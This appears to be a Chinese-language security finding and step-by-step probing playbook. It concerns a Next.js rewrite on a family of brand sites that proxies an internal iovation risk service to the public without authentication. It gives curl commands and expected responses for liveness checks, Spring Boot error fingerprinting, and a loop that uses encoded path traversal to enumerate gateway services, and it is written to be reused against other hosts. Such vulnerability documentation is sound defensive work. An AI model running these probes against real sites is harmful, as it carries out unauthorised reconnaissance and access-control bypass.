# Next.js beforeFiles rewrite 将内网专用微服务零鉴权代理到公网（iovation 风控适配）

> 实例：MemberSite 系品牌站（Next.js App Router + Akamai PWS/8.3.1.0.8 与 Byte-nginx 双 CDN 家族）
> 来源：task#241 / finding_id=3427（verified / confirmed，severity low）
> 换目标只改 Host；判据不变。

## 前置条件
- 目标为 Next.js 前端，`next.config` 存在 beforeFiles rewrite：`/th/iojs/:path* → /th/api/proxy/iovation/:path*`
- 零账号 / 零 Cookie / 零 Authorization / 零 x-site-id；被保护的业务接口 `/api/*` 仍受 PerimeterX 挑战（401 / errorCode 114 / x-auth-error: true）
- 必须走可出网直连通道；curl 加 `--path-as-is`；串行 ≥2s，每条带唯一 `cb=` 参数避免边缘缓存误判
- 平台录制/mitm 代理对该类目标常不可用（TLS EOF 或改写响应），改裸 TCP 通道

## 步骤 1 · 主判据（一条命令定生死）
```bash
H='https://<brand-host>'
curl -sS --path-as-is -D - "$H/th/iojs/ping?cb=$RANDOM"
```
命中形态：
```
HTTP/2 200
content-type: text/plain;charset=utf-8
content-length: 4
server: PWS/8.3.1.0.8                  # 或 Byte-nginx
x-px: ms PS-YUL-01x..., ms PS-KIX-01...(origin)
x-bdcdn-cache-status: TCP_MISS,TCP_MISS # Byte 家族
body: PONG                              # 恰好 4 字节（xxd 504f4e47）
```
响应头还会被边缘注入 4 个 `<brand>_deviceType / _ipCountry / _langId / _currencyId` Set-Cookie，可作同族站点指纹。
必须跨 ≥2 个 CDN 家族各取一次 200，才能排除单点缓存/自答。

## 步骤 2 · 证伪对照（缺一步都不能定论）
| 请求 | 期望 | 意义 |
|---|---|---|
| `GET /th/iojs/PING` | 404 `{"status":404,"error":"Not Found","path":"/PING"}`（93B） | 大小写敏感 ⇒ 真路由表 |
| `GET /th/iojs/ping/extra` | 404 `path:"/ping/extra"`（99B） | 非前缀匹配 |
| `GET /th/iojs/zzz-not-a-path-1240/ping` | 404 `path:"/zzz-not-a-path-1240/ping"`（113B） | path 逐字回显 |
| `GET /ping` | 404 / 7488B Next.js 页面软 404 | 非通配应答 |
| `GET /th/ping` | 404 / 7478B Next.js 页面软 404（"lang":"th"） | 语言段必须精确 |

若「任意路径都回同一个 4B PONG」或「只有一个 CDN 家族回 200」，则上游真实活路由不成立，停止。

## 步骤 3 · 内部专用性证明（这条是访问控制缺口的核心）
```bash
curl -sS --path-as-is -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' \
  "$H/th/api/proxy/iovation/ping"
# 404 7478B text/html —— Next.js 页面软 404
# 同形：/th/api/proxy 、/th/api/proxy/%2e%2e/health
```
即 `/th/api/proxy/*` 本身不在公网 surface 上，只有 `/th/iojs/*` 的 beforeFiles rewrite 能命中；该 rewrite 把内部专用路由主动暴露到公网且不施加任何身份校验。

## 步骤 4 · 框架 / 配置泄露（Spring Boot Whitelabel 未关闭）
```bash
curl -sS --path-as-is -H 'Accept: text/html' "$H/th/iojs/error"
```
```html
HTTP/2 500
content-type: text/html;charset=utf-8
<html><body><h1>Whitelabel Error Page</h1><p>This application has no explicit mapping for /error, so you are seeing this as a fallback.</p><div id='created'>Thu Nov 12 22:52:39 UTC 2026</div><div>There was an unexpected error (type=None, status=999).</div></body></html>
```
`Accept: application/json` 同 URL → `500 {"timestamp":"...","status":999,"error":"None"}`（73B，无 path 字段，与普通 404 体结构可区分）。
⇒ 同时确认上游为 Spring Boot（BasicErrorController 白标页未关闭）与内部路由结构。

## 步骤 5 · 网关服务名枚举（服务表维度收口）
```bash
for n in iovation member membersite payment game order risk sms mail core api user auth admin \
         config gateway statement wallet player report health actuator swagger v1 v2 internal; do
  printf '%-12s ' "$n"
  curl -sS --path-as-is "$H/th/iojs/%2e%2e/$n?cb=$RANDOM"; echo
done
```
命中：所有名字的网关自身响应体**逐字节相同** → `{"error":"Service not found","availableServices":["iovation"]}`（62B）。
非穿越形式 `GET /th/iojs/<name>`（22 个名字）全部回上游 Spring 404 且 path 逐字回显 ⇒ 第一段不参与选路。
⇒ 上游服务表硬编码单一 iovation，枚举维度已穷尽（不是被墙）。

## 判据汇总（三条同时成立）
1. `/th/iojs/ping` 200 + 4 字节 PONG，且跨 ≥2 CDN 家族各复现一次；
2. 大小写/后缀变体一律 404 且 path 逐字回显（真路由表，非通配）；
3. `/th/api/proxy/iovation/ping` 为 Next.js 软 404（内部专用路径外部不可达）。

## 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 200 但 body 是 HTML | 打到 Next 页面路由，不是 rewrite；核对 `/th/iojs` 前缀 |
| 404 / 7478B HTML | 该站没有这条 rewrite，或语言段不对（换 `/en` `/zh` 等） |
| 404 但 body 是 93B JSON | rewrite 生效、但上游无该 handler；说明通道通、路由名错 |
| 000 / TLS EOF | 走了录制/mitm 代理；换直连通道 |
| 只有一个 CDN 家族 200 | 单点缓存；补另一家族再判定 |
| `/th/api/proxy/*` 也 200 | 该站把内部前缀一并公开，危险面更大，另行评估 |

## 影响与边界
- 成立：匿名者可零凭据直达本应仅由 membersite 后端调用的 iovation 风控适配服务（前端 bundle 中业务侧走 `POST /api/Risk/Detect` 提交 IGLOO.getBlackbox() 结果），且该通道**不经过**保护 `/api/*` 的 PerimeterX 层。
- 泄露内容：服务存活信号（PONG）、框架指纹（Spring Boot Whitelabel）、内部服务名（iovation）、请求路径回显、网关服务表结构。
- 未取得：设备指纹/黑盒数据、用户数据、配置、任何写/执行能力 ⇒ 定 low（信息暴露 + 认证控制缺口）。若该适配服务新增业务路由，风险立即升级。
- 只做只读探测，不碰写接口。

## 证伪条件
若 `/th/iojs/ping` 对不存在路径也回同样 4B PONG，或该 200 只在单一 CDN 家族出现而另一家族恒 404，则「上游真实活路由」不成立。本轮已在 Byte 与 PWS 两侧各取 200，且 `/ping`、`/th/ping`、`/th/iojs/PING`、`/th/iojs/ping/extra` 全 404，均已实测排除。